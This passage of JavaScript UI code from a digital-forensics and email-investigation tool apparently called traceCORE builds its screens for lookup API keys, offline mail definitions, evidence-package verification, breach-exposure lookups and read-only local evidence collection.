    var OL_FREE = [['dns', 'Mail records', 'SPF, DKIM, DMARC, MX', 'Today\'s SPF, DKIM, DMARC and MX records for the sender\'s domain, from public DNS over HTTPS (Cloudflare, Google). Shows whether the domain\'s policy is none, quarantine or reject.'],
      ['rdap', 'Owner and domain age', 'RDAP registry lookup', 'Who owns a server address or domain, and when the domain was registered, from RDAP – the official registry lookup that replaced WHOIS. New domains are a strong warning sign.'],
      ['rbl', 'Blocklists', '12 public lists', 'Spamhaus, SpamCop, Barracuda and 9 other public DNS blocklists, asked through this computer\'s own DNS. Some networks block these lookups; the report then says they could not be checked.'],
      ['geo', 'Server location', 'Offline map on the drive', 'Country and city of a server address from the DB-IP Lite map kept on the drive, so it works offline. Refreshed once a month when online.']];
    var olK = OL_KEYS.filter(function (k) { return k[0] === s.olSel; })[0]; var olF = OL_FREE.filter(function (f) { return f[0] === s.olSel; })[0] || OL_FREE[0];
    var olVals = {
      olOffer: s.olOffer, toggleOlOffer: flip('olOffer'), olAsk: s.olAsk, toggleOlAsk: flip('olAsk'), olUsSubmit: s.olUsSubmit, toggleOlUsSubmit: flip('olUsSubmit'),
      olFree: [['Mail records (SPF, DKIM, DMARC, MX)', 'Public DNS over HTTPS (Cloudflare, Google)'], ['Who owns a server or domain, and domain age', 'RDAP – the official registry lookup'],
        ['Blocklists', 'About 24 public DNS blocklists (Spamhaus, Barracuda, SpamCop…) · Spamhaus limits free use, so heavy users should add MXToolbox'], ['Location of a server', 'Offline map on the drive (DB-IP Lite), refreshed online once a month']].map(function (f) { return { name: f[0], sub: f[1] }; }),
      olKeys: OL_KEYS.map(function (k) { var id = k[0]; var v = s.olKeys[id];
        return { name: k[1], sub: k[2], empty: !v, has: !!v, isUrlscan: id === 'us', draft: s.olDraft[id], err: s.olErr[id] || '',
          state: v ? 'ADDED' : 'NOT ADDED', pill: 'font-size: 12px; font-weight: 600; padding: 3px 10px; border-radius: 999px; ' + (v ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #e3e3e8; color: #3c3c43;'),
          masked: v ? '•••• •••• •••• ' + v.slice(-4) : '',
          setDraft: function (e) { var d = copy(self.state.olDraft); d[id] = e.target.value; self.setState({ olDraft: d }); },
          save: function () { var t = (self.state.olDraft[id] || '').trim(); var er = copy(self.state.olErr);
            if (t.length < 20 || (id === 'hibp' && !/^[0-9a-f]{32}$/i.test(t)) || (id === 'mx' && !/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i.test(t))) { er[id] = (id === 'mx' ? 'An MXToolbox key looks like 8-4-4-4-12 letters and numbers (xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx). Copy it from MXToolbox › API.' : 'That doesn\'t look like a ' + k[1] + ' key. Copy the whole key from your ' + k[1] + ' account page.'); self.setState({ olErr: er }); return; }
            var ks = copy(self.state.olKeys); ks[id] = t; var d = copy(self.state.olDraft); d[id] = ''; er[id] = '';
            self.setState({ olKeys: ks, olDraft: d, olErr: er, toast: k[1] + ' key works and is saved, encrypted, on this drive.' }); },
          test: function () { self.say(k[1] + ' key works. Today: ' + OL_USAGE[id]); },
          remove: function () { var ks = copy(self.state.olKeys); ks[id] = ''; self.setState({ olKeys: ks, toast: k[1] + ' key removed from this drive.' }); },
          get: function () { self.say(OTHER_NOTE + k[3] + ' in the browser.'); } }; }),
      olGroups: (function () {
        var it = function (id, name, short, state, on) { var sel = s.olSel === id; return { name: name, short: short, state: state, sel: sel, pick: function () { self.setState({ olSel: id }); },
          pill: 'flex: none; font-size: 11px; font-weight: 600; padding: 2px 8px; border-radius: 999px; ' + (on ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #e3e3e8; color: #3c3c43;'),
          style: 'width: 100%; display: flex; align-items: center; gap: 10px; min-height: 52px; padding: 6px 18px; border: 0; text-align: left; ' + (sel ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; };
        return [{ title: 'GENERAL', items: [it('when', 'When internet is found', s.olOffer ? (s.olAsk ? 'Offer, ask first' : 'Offer, no prompt') : 'Off', s.olOffer ? 'ON' : 'OFF', s.olOffer)] },
          { title: 'OFFLINE DEFINITIONS', items: [it('defs', 'Mail Intel definitions', 'Version ' + s.defVer + ' · ' + s.defAge, s.defAgeDays > 7 ? 'OLD' : 'CURRENT', s.defAgeDays <= 7)] },
          { title: 'FREE · NO KEY', items: OL_FREE.map(function (f) { return it(f[0], f[1], f[2], 'ON', true); }) },
          { title: 'OPTIONAL KEYS', items: OL_KEYS.map(function (k) { return it(k[0], k[1], k[2], s.olKeys[k[0]] ? 'ADDED' : 'NOT ADDED', !!s.olKeys[k[0]]); }) }];
      })(),
      defSignedText: ' · signed by Elemental Enterprise', defUpdNote: 'Updates check the Elemental pack first, then the public feeds directly. Reports warn when definitions are more than 7 days old and flag them red after 30.',
      olDetWhen: s.olSel === 'when', olDetDefs: s.olSel === 'defs', defVer: s.defVer, defAge: s.defAge, defLearned: s.defLearned, defMsg: s.defMsg, defUpdating: s.defUpd >= 0, defUpd: s.defUpd,
      defSources: (self.defsModel ? self.defsModel() : DEF_SOURCES).map(function (d) { return { name: d[0], what: d[1], count: d[2], from: d[3] }; }),
      defUpdate: function () { if (self.defsUpdate) { self.defsUpdate(); return; } self.setState({ defUpd: 0 }); self.tick('defs', 60, function () { var p = self.state.defUpd + 5; if (p >= 100) { self.setState({ defUpd: -1, defVer: '2026.11.27', defAge: 'updated today', defAgeDays: 0, toast: 'Definitions updated: Elemental pack 2026.11.27 and 4 public feeds. Signature checked.' }); return false; } self.setState({ defUpd: p }); return true; }); },
      defFromFile: function () { self.say(OTHER_NOTE + 'a file picker for a signed .tcdefs pack – for computers that never go online.'); },
      defPush: function () { self.setState({ defLearned: 0, toast: '37 items sent to the internal Elemental pack. Client names and addresses were removed first; only attacker domains, servers and app IDs were sent.' }); }, olDetFree: OL_FREE.some(function (f) { return f[0] === s.olSel; }), olDetKey: !!olK,
      olDetName: s.olSel === 'defs' ? 'Mail Intel definitions' : s.olSel === 'when' ? 'When internet is found' : olK ? olK[1] : olF[1], olDetText: s.olSel === 'defs' ? 'Like antivirus definitions for email: what traceCORE knows offline about phishing links, criminal servers, real mail services and known tricks. Every email report names the definitions version it used.' : s.olSel === 'when' ? 'Email check does everything it can offline. When this computer has internet, the report offers the online checks below.' : olK ? olK[4] : olF[3],
      olDetState: olK && s.olKeys[olK[0]] ? 'ADDED' : 'NOT ADDED', olDetPill: 'font-size: 12px; font-weight: 600; padding: 3px 10px; border-radius: 999px; ' + (olK && s.olKeys[olK[0]] ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #e3e3e8; color: #3c3c43;'), olDetPlan: olK ? olK[2] : '',
      olDetEmpty: !!olK && !s.olKeys[olK[0]] && !!s.kpUnlocked, olDetHas: !!olK && !!s.olKeys[olK[0]], olDetIsUrlscan: s.olSel === 'us',
      olDetUsage: olK ? 'Today: ' + OL_USAGE[olK[0]] : '', olDetIsMx: s.olSel === 'mx', olDetDraft: olK ? s.olDraft[olK[0]] : '', olDetErr: olK ? (s.olErr[olK[0]] || '') : '', olDetMasked: olK && s.olKeys[olK[0]] ? '•••• •••• •••• ' + s.olKeys[olK[0]].slice(-4) : '',
      kpState: s.kpUnlocked ? 'UNLOCKED' : (s.kpExists ? 'LOCKED' : 'NOT SET'),
      kpPill: 'font-size: 11px; font-weight: 600; padding: 2px 8px; border-radius: 999px; ' + (s.kpUnlocked ? 'background: #e3f6e8; color: #1c6b31;' : (s.kpExists ? 'background: #fff4e5; color: #8a5a00;' : 'background: #e3e3e8; color: #3c3c43;')),
      kpText: s.kpUnlocked ? 'Keys can be used and changed until traceCORE closes or you lock them.' : (s.kpExists ? 'Your keys are saved on this drive, encrypted. Unlock them to use them in online checks.' : 'Keys are saved encrypted with a passphrase you choose. It is never saved anywhere; if you forget it, remove the keys and add them again.'),
      kpNeedCreate: !s.kpExists, kpNeedUnlock: s.kpExists && !s.kpUnlocked, kpIsUnlocked: !!s.kpUnlocked, kpErr: s.kpErr,
      kpPass: s.kpPass, kpPass2: s.kpPass2, kpSetPass: set('kpPass'), kpSetPass2: set('kpPass2'),
      kpCreate: function () { self.kpCreate(); }, kpUnlock: function () { self.kpUnlock(); }, kpLock: function () { self.setState({ kpUnlocked: false, kpPass: '', kpSession: '', toast: 'Keys locked.' }); },
      olDetLocked: !!olK && !s.kpUnlocked, olDetLockedText: s.kpExists ? 'Unlock the drive passphrase to add or use keys.' : 'Set a drive passphrase first; keys are saved encrypted with it.',
      olGoPass: function () { self.setState({ olSel: 'when' }); },
      olForgetAll: function () { self.setState({ olKeys: { vt: '', us: '', mx: '' }, toast: 'All online lookup keys removed from this drive.' }); }
    };
    var olKv = olK ? olVals.olKeys.filter(function (x, i) { return OL_KEYS[i][0] === olK[0]; })[0] : null;
    olVals.olDetSetDraft = olKv ? olKv.setDraft : null; olVals.olDetSave = olKv ? olKv.save : null; olVals.olDetGet = olKv ? olKv.get : null; olVals.olDetTest = olKv ? olKv.test : null; olVals.olDetRemove = olKv ? olKv.remove : null;
    // ===== exchange packages (7.5 C2): Verify evidence screen, add-package and export dialogs
    var EXC = { changed: ['Changed', '#fbebeb', '#a1261c'], missing: ['Missing', '#fbebeb', '#a1261c'], extra: ['Extra', '#f9eeda', '#7a4b00'], unsafe: ['Unsafe', '#fbebeb', '#a1261c'], 'unsafe-name': ['Unsafe name', '#fbebeb', '#a1261c'], 'name-clash': ['Name clash', '#f9eeda', '#7a4b00'], custody: ['Custody', '#fbebeb', '#a1261c'], 'bad-manifest': ['Manifest', '#fbebeb', '#a1261c'], signature: ['Signature', '#fbebeb', '#a1261c'], 'too-big': ['Too large', '#fbebeb', '#a1261c'], duplicate: ['Duplicate', '#f9eeda', '#7a4b00'], 'not-package': ['Not readable', '#fbebeb', '#a1261c'], unreadable: ['Not readable', '#fbebeb', '#a1261c'] };
    var exMono = 'font: 12px/17px ui-monospace, Consolas, monospace; overflow-wrap: anywhere;', exTxt = 'overflow-wrap: anywhere;';
    function exView(x) {
      if (!x || !x.Result) { return null; }
      var r = x.Result, pkg = r.Kind === 'exchange package', src = r.Source || {}, acq = r.Acquisition || {}, probs = [].concat(r.Problems || []), n = probs.length;
      var rows = [];
      if (pkg) {
        rows.push(['Package', r.PackageId, exMono]);
        if (src.Os) { rows.push(['Collected from', [src.Device, ({ macos: 'macOS', linux: 'Linux', windows: 'Windows' }[src.Os] || src.Os) + (src.OsVersion ? ' ' + src.OsVersion : ''), src.Account ? 'account ' + src.Account : ''].filter(function (t) { return t; }).join(' · '), exTxt]); }
        if (acq.Examiner) { rows.push(['Collected by', acq.Examiner + (acq.Computer ? ' on ' + acq.Computer : '') + (acq.Method ? ' · ' + acq.Method : ''), exTxt]); }
        if (acq.StartUtc) { rows.push(['When', acq.StartUtc + ' to ' + acq.EndUtc, exTxt]); }
        if (acq.Scope) { rows.push(['Scope', acq.Scope, exTxt]); }
        if (acq.Errors && [].concat(acq.Errors).length) { rows.push(['Collector notes', [].concat(acq.Errors).join('; '), exTxt]); }
        var nc = [].concat(r.Coverage || []);
        if (nc.length) { rows.push(['Not collected', nc.map(function (c) { return (c.Definition || 'source') + ': ' + c.Status + (c.Why ? ' (' + c.Why + ')' : ''); }).join(' · '), exTxt]); }
      }
      rows.push([pkg ? 'Manifest SHA-256' : 'SHA256SUMS.txt SHA-256', r.ManifestSha256 || 'not read', exMono]);
      if (pkg) { rows.push(['Signature', r.Signed === 'not signed' ? 'Not signed. A verified package shows the files are unchanged since it was sealed; it does not show who sealed it.' : r.Signed, exTxt]); }
      rows.push(['Custody log', r.CustodyEntries ? r.CustodyEntries + ' entries' + (n && probs.some(function (p) { return p.Code === 'custody'; }) ? ', broken' : ', intact') : 'none', exTxt]);
      return {
        ok: !!r.Ok, pkg: pkg, name: x.Name, path: x.Path,
        bannerStyle: 'display: flex; gap: 12px; align-items: flex-start; padding: 14px 16px; border-radius: 14px; font-size: 14px; line-height: 20px; background: ' + (r.Ok ? '#e5f4e4; color: #174e1f;' : '#fbebeb; color: #7a1d15;'),
        icon: r.Ok ? '✓' : '✕', title: r.Ok ? 'Verified: every file matches' : 'Not verified: ' + n + ' problem' + (n === 1 ? '' : 's'),
        sub: (pkg ? 'Exchange package' : (r.Kind ? 'Evidence pack' : 'Not a package')) + ' · ' + r.Checked + ' of ' + r.Files + ' files ' + (r.Ok ? 'checked (' + r.Bytes + ' bytes)' : 'listed match') + (r.Ok ? (pkg ? ' · custody log intact · ' + (r.Signed === 'not signed' ? 'not signed' : 'signed') : '') : ' · do not rely on it; ask for a new copy from the person who collected it.'),
        rows: rows.map(function (q) { return { k: q[0], v: q[1], style: q[2] }; }),
        hasProblems: n > 0, problems: probs.slice(0, 100).map(function (p) { var c = EXC[p.Code] || ['Problem', '#fbebeb', '#a1261c']; return { label: c[0], chip: 'align-self: start; justify-self: start; font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; line-height: 18px; background: ' + c[1] + '; color: ' + c[2] + ';', item: p.Item, text: p.Text }; }),
        moreProblems: n > 100, moreText: 'and ' + (n - 100) + ' more in the saved report',
        canAdd: !!r.Ok && pkg && !!x.OpenCase, addLabel: 'Add to open case ' + (x.OpenCase || ''),
        foot: !r.Ok && pkg ? 'Adding to a case is not offered for a package that does not verify.' : (!pkg ? '' : (x.OpenCase ? '' : 'Open a case to add this package to it.'))
      };
    }
    // ===== exposure (7.5 G2)
    var xd = s.xpData || null, xpol = xd && xd.Policy ? xd.Policy : { AllowOnline: false, Providers: [] };
    var xl = function (a) { return a ? (Array.isArray(a) ? a : [a]) : []; };
    var xprov = xl(xpol.Providers), xres = xd ? xl(xd.Results) : [];
    var xmon = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    var xdate = function (t) { var m = /^(\d{4})-(\d\d)-(\d\d)/.exec(String(t || '')); return m ? (+m[3]) + ' ' + xmon[+m[2] - 1] + ' ' + m[1] : String(t || ''); };
    var xwhen = function (t) { var m = /^(\d{4})-(\d\d)-(\d\d)[ T](\d\d):(\d\d)/.exec(String(t || '')); return m ? xdate(t) + ' ' + m[4] + ':' + m[5] + ' UTC' : String(t || ''); };
    var xchip = function (bg, fg) { return 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; white-space: nowrap; background: ' + bg + '; color: ' + fg + ';'; };
    var xbr = function (rows) { return xl(rows).map(function (b) { var f = b.Fabricated ? ['Fabricated', '#fbebeb', '#a1261c'] : (b.Spam ? ['Spam list', '#ececf0', '#636366'] : (b.Verified ? ['Verified', '#e5f4e4', '#1d6b27'] : ['Unverified', '#fff4e0', '#7a4b00']));
      return { title: b.Title, domain: b.Domain, breached: xdate(b.Breached), added: xdate(b.Added), data: b.Data, flag: f[0], chip: xchip(f[1], f[2]) }; }); };
    var xfirst = function (k) { for (var i = 0; i < xres.length; i++) { if (xres[i].Kind === k) { return xres[i]; } } return null; };
    var xdom = xfirst('domain'), xcve = xfirst('cves');
    var xcats = xd ? xl(xd.Catalogs) : [], xhcat = xcats.filter(function (c) { return c.Id === 'hibp-catalog'; })[0];
    var xpProv = s.xpProv || 'hibp-account', xallowed = !!xpol.AllowOnline && xprov.indexOf(xpProv) >= 0;
    var xpAllowSel = s.xpAllow ? s.xpAllow.sel : {};
    var xpv = s.xpPrev || null;
    var xpVals = {
      isExposure: s.screen === 'exposure', xpLoading: !xd && s.screen === 'exposure', xpReady: !!xd,
      xpCrumb: xd ? ('CASE · ' + (s.xpCrumbText || xd.CaseName)).toUpperCase() : '',
      xpBandStyle: 'display: flex; gap: 12px; align-items: flex-start; padding: 12px 16px; border-radius: 14px; font-size: 13px; ' + (xpol.AllowOnline ? 'background: #fff4e0; color: #6b4200;' : 'background: #ececf0; color: #3c3c43;'),
      xpBandMark: xpol.AllowOnline ? '!' : '●', xpBandHead: xpol.AllowOnline ? 'Online lookups allowed for this case' : 'Offline.',
      xpBandText: xpol.AllowOnline ? '(' + xprov.map(function (p) { return p === 'hibp-account' ? 'account lookup' : 'domain search'; }).join(', ') + ') by ' + xpol.By + ', ' + xwhen(xpol.WhenUtc) + ': "' + xpol.Reason + '"' : 'Nothing about this case is sent anywhere. Checks below use catalogues on the drive.',
      xpBandLink: xpol.AllowOnline ? 'Stop lookups' : 'Allow online lookups for this case…',
      xpBandAction: function () { if (xpol.AllowOnline) { self.xpDoAllow({ Allow: false, Providers: [], Reason: '' }); } else { self.setState({ xpAllow: { sel: { 'hibp-account': true }, reason: '' } }); } },
      xpDomain: s.xpDomain || '', xpSetDomain: function (e) { self.setState({ xpDomain: e.target.value }); }, xpCheckDomain: function () { self.xpRun('expDomain', { Domain: self.state.xpDomain || '' }); },
      xpHasDom: !!xdom, xpDomTitle: xdom ? xdom.Title : '', xpDomAny: !!xdom && xl(xdom.Rows).length > 0, xpDomRows: xdom ? xbr(xdom.Rows) : [],
      xpDomNote: xdom ? xdom.Note + ' Checked ' + xwhen(xdom.When) + '. Source: Have I Been Pwned (haveibeenpwned.com), CC BY 4.0.' : '',
      xpNoHibpCat: !!xd && !(xhcat && xhcat.Present),
      xpCveText: s.xpCveText || '', xpSetCves: function (e) { self.setState({ xpCveText: e.target.value }); }, xpCheckCves: function () { self.xpRun('expCves', { Text: self.state.xpCveText || '' }); },
      xpHasCve: !!xcve, xpCveNote: xcve ? xcve.Note : '',
      xpCveRows: xcve ? xl(xcve.Rows).map(function (v) { return { cve: v.Cve, kev: v.InKev ? 'Listed ' + xdate(v.KevAdded) : 'Not listed', chip: v.InKev ? xchip('#fbebeb', '#a1261c') : xchip('#ececf0', '#636366'), what: v.KevWhat,
        epss: v.Epss < 0 ? 'no score' : (Math.round(v.Epss * 10000) / 100) + '% · ' + (v.Pct >= 0.99 ? 'top ' + (Math.round((1 - v.Pct) * 1000) / 10) + '%' : Math.round(v.Pct * 100) + 'th percentile') }; }) : [],
      xpBothAllowed: !!xpol.AllowOnline && xprov.length > 1,
      xpProvTabs: [['hibp-account', 'Email address'], ['hibp-domain', 'Verified domain']].map(function (t) { return { label: t[1], style: seg(xpProv === t[0]), go: function () { self.setState({ xpProv: t[0] }); } }; }),
      xpValue: s.xpValue || '', xpSetValue: function (e) { self.setState({ xpValue: e.target.value }); },
      xpValueHint: xpProv === 'hibp-domain' ? 'northwind.example' : 'name@northwind.example',
      xpLookupOff: !xallowed, xpOffWhy: !xpol.AllowOnline ? 'Allow online lookups for this case first.' : 'This lookup is not allowed for this case.',
      xpAsk: function () { var v = (self.state.xpValue || '').trim(); if (!v) { self.say('Type the ' + (xpProv === 'hibp-domain' ? 'domain' : 'email address') + ' first.'); return; } self.xpDoPreview(xpProv, v); },
      xpFails: xl(s.xpFails).map(function (f) { return { title: f.Value + ' · not answered', kind: { quota: 'Rate limit', denied: 'Refused', 'no-key': 'No key', unavailable: 'Unavailable', malformed: 'Unreadable', 'bad-request': 'Not accepted', cancelled: 'Cancelled' }[f.Kind] || f.Kind, text: f.Message + ' Recorded in the custody log.' }; }),
      xpLookups: xres.filter(function (r) { return r.Kind === 'hibp-account' || r.Kind === 'hibp-domain'; }).slice(0, 20).map(function (r) {
        var rows = xl(r.Rows);
        return { title: r.Title, when: 'Looked up ' + xwhen(r.When), isAccount: r.Kind === 'hibp-account', isDomain: r.Kind === 'hibp-domain', any: rows.length > 0, rows: r.Kind === 'hibp-account' ? xbr(rows) : [],
          aliases: r.Kind === 'hibp-domain' ? rows.map(function (a) { return { alias: a.Alias, breaches: a.Breaches }; }) : [],
          note: (r.Found ? r.Note : 'Have I Been Pwned has no public record for this ' + (r.Kind === 'hibp-domain' ? 'domain' : 'address') + '. That does not show it was never exposed.') + (r.Fingerprint ? ' Answer fingerprint ' + String(r.Fingerprint).slice(0, 4) + '…' + String(r.Fingerprint).slice(-4) + ' · saved read-only in this case and in the custody log.' : '') + ' Source: Have I Been Pwned, CC BY 4.0.',
          finding: function () { self.xpDoFinding(r); }, open: function () { self.xpOpenFile(r); } }; }),
      xpCats: xcats.map(function (c) { return { text: c.Name + (c.Present ? ' · ' + Number(c.Entries).toLocaleString('en-US') + (c.Id === 'epss' ? ' CVEs · scores of ' + xdate(c.ScoreDate) : (c.Id === 'kev' ? '' : ' breaches')) + ' · downloaded ' + xdate(c.Downloaded) + (c.Intact ? '' : ' · DOES NOT MATCH ITS FINGERPRINT, update it') : ' · not on this drive'),
        label: c.Present ? 'Update' : 'Download', update: function () { self.xpRun('expCatalog', { Provider: c.Id }); } }; }),
      xpBusy: !!s.xpBusy, xpMozilla: function () { if (self.xpLink) { self.xpLink('https://monitor.mozilla.org/'); } else { self.setState({ toast: 'monitor.mozilla.org opens in the browser (prototype).' }); } },
      xpAllowOn: !!s.xpAllow,
      xpAllowRows: [['hibp-account', 'Have I Been Pwned: account lookup', 'Sends one email address at a time to haveibeenpwned.com (Australia). Your own key.'], ['hibp-domain', 'Have I Been Pwned: domain search', 'Sends one domain you have verified on your HIBP dashboard. Your own key.']].map(function (r) {
        return { name: r[1], text: r[2], on: !!xpAllowSel[r[0]], toggle: function () { var a = Object.assign({}, self.state.xpAllow); a.sel = Object.assign({}, a.sel); a.sel[r[0]] = !a.sel[r[0]]; self.setState({ xpAllow: a }); } }; }),
      xpReason: s.xpAllow ? s.xpAllow.reason : '', xpSetReason: function (e) { var a = Object.assign({}, self.state.xpAllow); a.reason = e.target.value; self.setState({ xpAllow: a }); },
      xpAllowCancel: function () { self.setState({ xpAllow: null }); },
      xpAllowGo: function () { var a = self.state.xpAllow; var p = Object.keys(a.sel).filter(function (k) { return a.sel[k]; }); if (!p.length) { self.say('Choose at least one lookup.'); return; } if (!(a.reason || '').trim()) { self.say('Say why lookups are allowed for this case.'); return; } self.xpDoAllow({ Allow: true, Providers: p, Reason: a.reason }); },
      xpPrevOn: !!xpv, xpPrevTitle: xpv ? 'Look up ' + xpv.Sends + '?' : '',
      xpPrevRows: xpv ? [['Sends', xpv.Sends + ' (' + xpv.What + ')'], ['To', xpv.To + ', Have I Been Pwned API v3'], ['With', xpv.Key], ['Not sent', xpv.NotSent], ['Kept', xpv.Kept], ['Allowed by', xpol.By + ', ' + xwhen(xpol.WhenUtc) + ': "' + xpol.Reason + '"']].map(function (r) { return { k: r[0], v: r[1] }; }) : [],
      xpNeedPass: !!xpv && !s.kpSession && !!(xd && xd.HibpKey), xpNoKey: !!xpv && !!xd && !xd.HibpKey, xpPass: s.xpPass || '', xpSetPass: function (e) { self.setState({ xpPass: e.target.value }); },
      xpPrevCancel: function () { self.setState({ xpPrev: null, xpPass: '' }); }, xpCantSend: !!s.xpBusy || !(xd && xd.HibpKey), xpSendLabel: s.xpBusy ? 'Sending…' : 'Send this lookup',
      xpSend: function () { self.xpDoLookup(); }
    };
    // ===== collect from this computer (7.5 F2)
    var clS = s.clSetup === undefined ? CL_SAMPLE.setup : s.clSetup, clSt = s.clStatus === undefined ? CL_SAMPLE.status : s.clStatus, clR = s.clResult === undefined ? CL_SAMPLE.result : s.clResult;
    var clView = s.clView || 'setup', clMac = clS ? clS.Os === 'macos' : true, clPlace = clMac ? 'Mac' : 'computer';
    var clProf = s.clProfile || (clS && clS.Profile) || 'triage', clDays = s.clDays || 7, clLiveOn = s.clLive === undefined ? true : !!s.clLive;
    var clUsersOn = s.clUsersOn || null;
    var clUsersList = clS && clS.Users ? (Array.isArray(clS.Users) ? clS.Users : [clS.Users]) : [];
    function clUserOn(u) { return clUsersOn ? !!clUsersOn[u.Name] : !!u.Me || clUsersList.length === 1; }
    var clAdminOn = s.clAdmin === undefined ? !!(clS && clS.Admin && clS.CanPrompt && !clS.IsRoot) : !!s.clAdmin;
    var clChip = function (st) { var m = { collected: ['#e5f4e4', '#1d6b27', 'Collected'], partial: ['#fff4e0', '#7a4b00', 'Partial'], denied: ['#fbebeb', '#a1261c', 'Denied'], absent: ['#ececf0', '#636366', 'Not here'], failed: ['#fbebeb', '#a1261c', 'Failed'], running: ['#e8f1fc', '#0a6cdb', 'Copying'], 'skipped by scope': ['#ececf0', '#636366', 'Skipped'] }[st] || ['#f4f4f6', '#8e8e93', st || 'Waiting'];
      return { style: 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; justify-self: start; white-space: nowrap; background: ' + m[0] + '; color: ' + m[1] + ';', label: m[2] }; };
    var clStageNames = [['running state', 'Running state'], ['files', 'Files'], ['system log', 'System log (' + (clSt ? clSt.LogDays : 7) + ' days)'], ['seal', 'Seal and verify']];
    var clStageIdx = clSt ? ({ 'running state': 0, files: 1, 'system log': 2, seal: 3 }[clSt.Stage]) : undefined;
    var clRecentList = clSt && clSt.Recent ? (Array.isArray(clSt.Recent) ? clSt.Recent : [clSt.Recent]) : [];
    var clCounts = clR && clR.Counts ? clR.Counts : {};
    var clDeniedList = clR && clR.Denied ? (Array.isArray(clR.Denied) ? clR.Denied : [clR.Denied]) : [], clPartialList = clR && clR.Partial ? (Array.isArray(clR.Partial) ? clR.Partial : [clR.Partial]) : [];
    var clBox = function (bg, fg) { return 'display: flex; gap: 12px; padding: 12px 14px; border-radius: 12px; font-size: 13px; background: ' + bg + '; color: ' + fg + ';'; };
    var clVals = {
      isCollect: s.screen === 'collect',
      clCrumb: clS && clS.HasCase ? ('CASE · ' + [clS.Client, clS.MatterName, clS.CaseName].filter(function (x) { return x; }).join(' › ')).toUpperCase() : 'NO CASE OPEN',
      clTitle: clView === 'running' ? 'Collecting from this ' + clPlace : (clView === 'done' ? 'Collection added to the case' : 'Collect from this computer'),
      clShowSub: clView === 'setup' || clView === 'running',
      clSub: clView === 'running' && clSt ? [clSt.Profile, 'accounts ' + ((clSt.Users || []).length ? [].concat(clSt.Users).join(', ') : 'all'), 'last ' + clSt.LogDays + ' days', clSt.Admin ? 'with administrator rights' : 'without administrator rights'].join(' · ')
        : 'Copies evidence from this ' + clPlace + ', read-only, into an exchange package in the open case. Nothing is installed on this ' + clPlace + ' and nothing on it is changed.',
      clLoading: !!s.clLoading,
      clNoCase: !s.clLoading && clView === 'setup' && !!clS && !clS.HasCase,
      clNoTool: !s.clLoading && clView === 'setup' && !!clS && clS.HasCase && !clS.HasCollector,
      clToolPath: clMac ? 'platform/macos/tccollect' : 'platform/linux-x64/tccollect (or linux-arm64)',
      clSetupOn: !s.clLoading && clView === 'setup' && !!clS && clS.HasCase && clS.HasCollector,
      clIsMac: clMac,
      clProfiles: clS && clS.Profiles ? [].concat(clS.Profiles) : [], clProfile: clProf,
      clSetProfile: function (e) { self.setState({ clProfile: e.target.value }); if (self.clReplan) { self.clReplan(e.target.value); } },
      clUserRows: clUsersList.map(function (u) { var on = clUserOn(u); return { label: u.Name + (u.Me ? ' (signed in now)' : ''), on: on, toggle: function () { var m = {}; clUsersList.forEach(function (x) { m[x.Name] = clUserOn(x); }); m[u.Name] = !on; self.setState({ clUsersOn: m }); } }; }),
      clDayTabs: [3, 7, 14, 30].map(function (d) { return { label: d + ' days', style: seg(clDays === d), go: function () { self.setState({ clDays: d }); } }; }),
      clLive: clLiveOn, clFlipLive: function () { self.setState({ clLive: !clLiveOn }); },
      clLiveText: clMac ? 'Programs, network connections and who is signed in, first, before files are copied' : 'Programs, connections, routes and neighbours, who is signed in, first',
      clPriv: !!s.clPriv, clFlipPriv: function () { self.setState({ clPriv: !s.clPriv }); },
      clPlanLine: clS ? clS.Sources + ' sources from the definitions pack ' + clS.Definitions + (clS.FreeGB ? ' · ' + clS.FreeGB + ' GB free on the drive' : '') : '',
      clShowPlan: !!s.clShowPlan, clPlanBtn: s.clShowPlan ? 'Hide the list' : 'See the list', clTogglePlan: function () { self.setState({ clShowPlan: !s.clShowPlan }); },
      clPlanText: clS && clS.Plan ? [].concat(clS.Plan).map(function (x) { return x.Name; }).join(' · ') : '',
      clAllowsTitle: clMac ? 'WHAT THIS MAC ALLOWS' : 'WHAT THIS COMPUTER ALLOWS',
      clFdaOff: clMac && !!clS && !!clS.FdaOff, clFdaOn: clMac && !!clS && !clS.FdaOff, clOpenPrivacy: function () { self.clPrivacy(); },
      clAdminBox: clS && (clS.Admin || clS.IsRoot) ? clBox('#e8f1fc', '#0b3d75') : clBox('#fff4e0', '#6b4200'), clAdminMark: clS && (clS.Admin || clS.IsRoot) ? 'i' : '!',
      clAdminHead: clS ? (clS.IsRoot ? 'Running with administrator rights.' : 'Running as ' + clS.Me + (clS.Admin ? ', an administrator.' : ', without administrator rights.')) : '',
      clAdminText: clS && clS.IsRoot ? '' : (clMac ? 'The system log and other accounts\' files need administrator rights.' : 'The sign-in log (auth.log), the audit log and other accounts\' journals need administrator rights; without them they are recorded as denied.'),
      clCanElevate: !!clS && !clS.IsRoot && !!clS.CanPrompt, clAdmin: clAdminOn, clFlipAdmin: function () { self.setState({ clAdmin: !clAdminOn }); },
      clAdminOpt: clMac ? 'Use administrator rights for this collection. macOS asks for the password; traceCORE never sees or keeps it.' : 'Use administrator rights. The system asks for the password (pkexec); traceCORE never sees or keeps it.',
      clDestBox: clS && clS.OnTarget ? clBox('#fbebeb', '#7a1d15') : clBox('#e5f4e4', '#174e1f'), clDestMark: clS && clS.OnTarget ? '✕' : '✓',
      clDestText: clS && clS.OnTarget ? 'traceCORE is running from this ' + clPlace + '\'s own disk, so the package would be written to the computer being examined. Run traceCORE from the traceCORE drive.' : 'The traceCORE drive is a separate disk' + (clS && clS.FreeGB ? ' (' + clS.FreeGB + ' GB free)' : '') + ', so nothing is written to this ' + clPlace + '.',
